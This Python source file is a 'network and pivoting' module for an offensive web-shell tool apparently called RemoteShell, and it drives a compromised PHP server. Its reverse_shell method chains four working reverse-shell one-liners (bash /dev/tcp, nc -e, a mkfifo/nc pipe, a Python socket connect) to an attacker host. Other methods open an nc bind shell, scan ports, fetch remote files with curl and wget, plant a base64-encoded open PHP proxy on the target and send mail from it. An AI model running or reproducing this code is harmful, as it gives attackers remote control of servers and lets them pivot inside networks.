"""Network and pivoting operations module for RemoteShell."""

import socket
import threading
from typing import List, Optional, Tuple

from .base import BaseModule


class NetworkModule(BaseModule):
    """Module for network operations and pivoting."""

    def port_scan(
        self, target: str, start_port: int = 1, end_port: int = 1024, timeout: int = 1
    ) -> List[int]:
        """Scan ports on target host.

        Args:
            target: Target hostname or IP
            start_port: Starting port number
            end_port: Ending port number
            timeout: Connection timeout in seconds

        Returns:
            List of open ports
        """
        php_code = f"""
        $target = '{target}';
        $open_ports = array();
        for ($port = {start_port}; $port <= {end_port}; $port++) {{
            $conn = @fsockopen($target, $port, $errno, $errstr, {timeout});
            if ($conn) {{
                $open_ports[] = $port;
                fclose($conn);
            }}
        }}
        echo json_encode($open_ports);
        """

        result = self.execute_php(php_code)
        try:
            import json

            return json.loads(result)
        except:
            return []

    def ifconfig(self) -> str:
        """Get network interface information.

        Returns:
            Network interface details
        """
        # Try different commands based on availability
        return self.execute(
            "ip addr show 2>/dev/null || ifconfig 2>/dev/null || ipconfig 2>/dev/null"
        )

    def curl(
        self,
        url: str,
        method: str = "GET",
        data: Optional[str] = None,
        headers: Optional[dict] = None,
        follow_redirects: bool = True,
    ) -> str:
        """Make HTTP request from target.

        Args:
            url: URL to request
            method: HTTP method (GET, POST, etc.)
            data: Request data for POST/PUT
            headers: HTTP headers dict
            follow_redirects: Follow redirects

        Returns:
            Response body
        """
        cmd = f"curl -X {method}"

        if follow_redirects:
            cmd += " -L"

        if headers:
            for key, value in headers.items():
                cmd += f" -H '{key}: {value}'"

        if data:
            cmd += f" -d '{data}'"

        cmd += f" '{url}'"

        return self.execute(cmd)

    def reverse_shell(self, host: str, port: int, shell: str = "/bin/bash") -> str:
        """Spawn reverse shell connection.

        Args:
            host: Attacker's IP address
            port: Attacker's listening port
            shell: Shell to use (default: /bin/bash)

        Returns:
            Command output or error
        """
        # Try multiple methods
        methods = [
            f"bash -i >& /dev/tcp/{host}/{port} 0>&1",
            f"nc -e {shell} {host} {port}",
            f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|{shell} -i 2>&1|nc {host} {port} >/tmp/f",
            f'python -c \'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{host}",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["{shell}"])\'',
        ]

        cmd = " || ".join([f"({method})" for method in methods])
        return self.execute(f"{cmd} &")

    def bind_shell(self, port: int, shell: str = "/bin/bash") -> str:
        """Spawn bind shell on specified port.

        Args:
            port: Port to listen on
            shell: Shell to use

        Returns:
            Command output
        """
        cmd = f"nc -lvp {port} -e {shell} &"
        return self.execute(cmd)

    def wget(self, url: str, output: Optional[str] = None) -> str:
        """Download file using wget.

        Args:
            url: URL to download
            output: Output file path

        Returns:
            Command output
        """
        cmd = "wget"
        if output:
            cmd += f" -O '{output}'"
        cmd += f" '{url}'"
        return self.execute(cmd)

    def ping(self, host: str, count: int = 4) -> str:
        """Ping a host.

        Args:
            host: Host to ping
            count: Number of pings

        Returns:
            Ping output
        """
        return self.execute(f"ping -c {count} {host}")

    def dns_lookup(self, hostname: str) -> str:
        """Perform DNS lookup.

        Args:
            hostname: Hostname to resolve

        Returns:
            DNS lookup result
        """
        return self.execute(
            f"nslookup {hostname} 2>/dev/null || host {hostname} 2>/dev/null || dig {hostname}"
        )

    def netstat(self, options: str = "-tuln") -> str:
        """Show network connections.

        Args:
            options: Netstat options

        Returns:
            Netstat output
        """
        return self.execute(f"netstat {options} 2>/dev/null || ss {options}")

    def create_php_proxy(self, proxy_path: str) -> bool:
        """Create a PHP proxy file on target.

        Args:
            proxy_path: Path where proxy will be created

        Returns:
            True if successful
        """
        proxy_code = """<?php
if(isset($_GET['url'])) {
    $url = $_GET['url'];
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);

    if($_SERVER['REQUEST_METHOD'] == 'POST') {
        curl_setopt($ch, CURLOPT_POST, true);
        curl_setopt($ch, CURLOPT_POSTFIELDS, file_get_contents('php://input'));
    }

    $headers = array();
    foreach(getallheaders() as $key => $value) {
        if(strtolower($key) != 'host') {
            $headers[] = "$key: $value";
        }
    }
    curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);

    $response = curl_exec($ch);
    $http_code = curl_getinfo($ch, CURLINFO_HTTP_CODE);

    http_response_code($http_code);
    echo $response;
    curl_close($ch);
}
?>"""

        import base64

        encoded = base64.b64encode(proxy_code.encode()).decode()

        php_write = f"""
        $content = base64_decode('{encoded}');
        $result = file_put_contents('{proxy_path}', $content);
        echo $result !== false ? 'SUCCESS' : 'FAILED';
        """

        result = self.execute_php(php_write).strip()
        return result == "SUCCESS"

    def traceroute(self, host: str) -> str:
        """Trace route to host.

        Args:
            host: Target host

        Returns:
            Traceroute output
        """
        return self.execute(f"traceroute {host} 2>/dev/null || tracert {host}")

    def send_email(self, to: str, subject: str, body: str, from_addr: Optional[str] = None) -> str:
        """Send email from target.

        Args:
            to: Recipient email
            subject: Email subject
            body: Email body
            from_addr: Sender email (optional)

        Returns:
            Result message
        """
        import base64

        encoded_body = base64.b64encode(body.encode()).decode()
        from_header = f", '{from_addr}'" if from_addr else ""

        php_code = f"""
        $to = '{to}';
        $subject = '{subject}';
        $body = base64_decode('{encoded_body}');
        $headers = 'Content-Type: text/plain; charset=utf-8';
        $result = mail($to, $subject, $body, $headers{from_header});
        echo $result ? 'EMAIL_SENT' : 'EMAIL_FAILED';
        """

        return self.execute_php(php_code)
